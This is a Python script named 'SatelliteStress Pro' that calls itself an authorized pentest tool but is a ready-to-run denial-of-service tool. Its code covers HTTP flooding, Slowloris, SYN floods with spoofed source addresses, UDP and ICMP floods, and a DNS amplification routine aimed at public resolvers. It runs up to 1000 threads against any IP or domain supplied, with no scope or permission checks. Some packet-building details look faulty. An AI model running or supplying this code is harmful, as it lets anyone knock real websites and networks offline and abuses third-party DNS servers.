#!/usr/bin/env python3
"""
SatelliteStress Pro - IP & Domain DDoS Pentest Tool
Authorized testing only - IP and domain targets supported
"""
import threading
import socket
import time
import random
import requests
import urllib3
import ssl
import struct
import sys
import argparse
import signal
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime
import dns.resolver

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class SatelliteStressPro:
    def __init__(self, target, threads=500, duration=60):
        self.target = target
        self.is_ip = self._is_ip(target)
        self.target_ip = self._resolve_target(target)
        self.target_port = 80
        self.threads = threads
        self.duration = duration
        self.running = True
        self.stats = {'packets': 0, 'errors': 0}
        self.lock = threading.Lock()
        
    def _is_ip(self, target):
        return all(c.isdigit() or c in '.-' for c in target) and len(target.split('.')) == 4
    
    def _resolve_target(self, target):
        if self._is_ip(target):
            return target
        try:
            return socket.gethostbyname(target)
        except:
            return target
    
    def update_stats(self, success=True):
        with self.lock:
            if success:
                self.stats['packets'] += 1
            else:
                self.stats['errors'] += 1
    
    def header_generator(self):
        user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
            'Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15'
        ]
        return {
            'User-Agent': random.choice(user_agents),
            'Accept': 'text/html,application/xhtml+xml,*/*',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
            'Cache-Control': 'no-cache'
        }
    
    # LAYER 7 - HTTP FLOOD
    def http_flood(self):
        session = requests.Session()
        session.verify = False
        while self.running:
            try:
                headers = self.header_generator()
                path = random.choice(['/', '/index.php', '/api', '/login', '/wp-admin'])
                params = f'?{random.randint(1,999999)}={int(time.time())}'
                url = f"http://{self.target_ip}:{self.target_port}{path}{params}"
                response = session.get(url, headers=headers, timeout=5)
                self.update_stats(True)
            except:
                self.update_stats(False)
    
    # LAYER 7 - SLOWLORIS
    def slowloris(self):
        while self.running:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(5)
                sock.connect((self.target_ip, self.target_port))
                
                sock.send(f"GET /?{random.randint(0,2000)} HTTP/1.1\r\n".encode())
                sock.send(f"Host: {self.target_ip}\r\n".encode())
                
                sent = 0
                while self.running and sent < 4:
                    sock.send(f"X-a: {random._urandom(100).hex()}\r\n".encode())
                    sent += 1
                    time.sleep(0.15)
                sock.close()
                self.update_stats(True)
            except:
                self.update_stats(False)
    
    # LAYER 4 - SYN FLOOD
    def syn_flood(self):
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
        sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        
        while self.running:
            try:
                source_ip = f"{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}"
                source_port = random.randint(1024, 65535)
                
                ip_header = self._create_ip_header(source_ip, self.target_ip)
                tcp_header = self._create_syn_tcp_header(source_port, 80)
                
                packet = ip_header + tcp_header
                sock.sendto(packet, (self.target_ip, 0))
                self.update_stats(True)
            except:
                self.update_stats(False)
    
    def _create_ip_header(self, src_ip, dst_ip):
        version = 4
        ihl = 5
        tos = 0
        tot_len = 40
        id = random.randint(1000, 65535)
        frag_off = 0
        ttl = 255
        protocol = socket.IPPROTO_TCP
        check = 0
        src_addr = socket.inet_aton(src_ip)
        dst_addr = socket.inet_aton(dst_ip)
        
        ip_header = struct.pack('!BBHHHBBH4s4s', version, ihl, tos, tot_len, id, frag_off, ttl, protocol, check, src_addr, dst_addr)
        return ip_header
    
    def _create_syn_tcp_header(self, src_port, dst_port):
        seq = 0
        ack_seq = 0
        doff = 5
        fin = 0; syn = 1; rst = 0; psh = 0; ack = 0; urg = 0
        window = socket.htons(5840)
        check = 0
        urg_ptr = 0
        
        offset_res = (doff << 4) + 0
        tcp_flags = fin + (syn << 1) + (rst << 2) + (psh << 3) + (ack << 4) + (urg << 5)
        tcp_header = struct.pack('!HHLLBBHHH', src_port, dst_port, seq, ack_seq, offset_res, tcp_flags, window, check, urg_ptr)
        return tcp_header
    
    # LAYER 4 - UDP FLOOD
    def udp_flood(self):
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        bytes = random._urandom(1024)
        while self.running:
            try:
                port = random.randint(1, 65535)
                sock.sendto(bytes, (self.target_ip, port))
                self.update_stats(True)
            except:
                self.update_stats(False)
    
    # LAYER 4 - ICMP FLOOD
    def icmp_flood(self):
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
        while self.running:
            try:
                icmp_type = 8  # Echo request
                icmp_code = 0
                icmp_checksum = 0
                icmp_id = random.randint(1, 65535)
                icmp_seq = random.randint(1, 65535)
                data = random._urandom(1400)
                
                icmp_header = struct.pack("!BBHHH", icmp_type, icmp_code, icmp_checksum, icmp_id, icmp_seq) + data
                sock.sendto(icmp_header, (self.target_ip, 0))
                self.update_stats(True)
            except:
                self.update_stats(False)
    
    # AMP - DNS AMPLIFICATION
    def dns_amplification(self):
        dns_servers = ['8.8.8.8', '1.1.1.1', '208.67.222.222']
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        
        while self.running:
            try:
                dns_server = random.choice(dns_servers)
                # ANY query for maximum amplification
                query = b'\x00\x01\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x03www\x07example\x03com\x00\x00\xff\x00\x01'
                sock.sendto(query, (dns_server, 53))
                self.update_stats(True)
            except:
                self.update_stats(False)
    
    def stats_printer(self):
        start_time = time.time()
        while self.running:
            time.sleep(1)
            elapsed = time.time() - start_time
            pps = self.stats['packets'] / elapsed if elapsed > 0 else 0
            print(f"\r[{datetime.now().strftime('%H:%M:%S')}] PPS: {pps:.0f} | Total: {self.stats['packets']:,} | Errors: {self.stats['errors']:,} | Target: {self.target_ip}", end='', flush=True)
    
    def signal_handler(self, sig, frame):
        self.running = False
        print(f"\n\n[+] Pentest stopped. Final: {self.stats['packets']:,} packets in {self.duration}s")

def main():
    parser = argparse.ArgumentParser(description='SatelliteStress Pro - IP/Domain Pentest Tool')
    parser.add_argument('target', help='Target IP or domain (192.168.1.1 or example.com)')
    parser.add_argument('-t', '--threads', type=int, default=1000, help='Threads (default: 1000)')
    parser.add_argument('-d', '--duration', type=int, default=60, help='Duration seconds (default: 60)')
    parser.add_argument('-p', '--port', type=int, default=80, help='Target port (default: 80)')
    parser.add_argument('--syn', action='store_true', help='SYN flood only')
    parser.add_argument('--udp', action='store_true', help='UDP flood only')
    parser.add_argument('--icmp', action='store_true', help='ICMP flood only')
    parser.add_argument('--http', action='store_true', help='HTTP flood only')
    parser.add_argument('--slow', action='store_true', help='Slowloris only')
    parser.add_argument('--dns', action='store_true', help='DNS amplification only')
    parser.add_argument('--all', action='store_true', help='All vectors')
    
    args = parser.parse_args()
    
    stresser = SatelliteStressPro(args.target, args.threads, args.duration)
    stresser.target_port = args.port
    
    print(f"[+] SatelliteStress Pro starting pentest")
    print(f"[+] Target: {args.target} -> {stresser.target_ip}:{args.port}")
    print(f"[+] Threads: {args.threads} | Duration: {args.duration}s")
    
    signal.signal(signal.SIGINT, stresser.signal_handler)
    
    stats_thread = threading.Thread(target=stresser.stats_printer, daemon=True)
    stats_thread.start()
    
    with ThreadPoolExecutor(max_workers=args.threads) as executor:
        attacks = []
        
        if args.all or args.syn:
            attacks.extend([stresser.syn_flood] * (args.threads // 4))
        if args.all or args.udp:
            attacks.extend([stresser.udp_flood] * (args.threads // 4))
        if args.all or args.icmp:
            attacks.extend([stresser.icmp_flood] * (args.threads // 4))
        if args.all or args.http:
            attacks.extend([stresser.http_flood] * (args.threads // 4))
        if args.all or args.slow:
            attacks.extend([stresser.slowloris] * (args.threads // 4))
        if args.all or args.dns:
            attacks.extend([stresser.dns_amplification] * (args.threads // 4))
        
        random.shuffle(attacks)
        for attack in attacks[:args.threads]:
            executor.submit(attack)
    
    time.sleep(args.duration)
    stresser.running = False

if __name__ == "__main__":
    main()
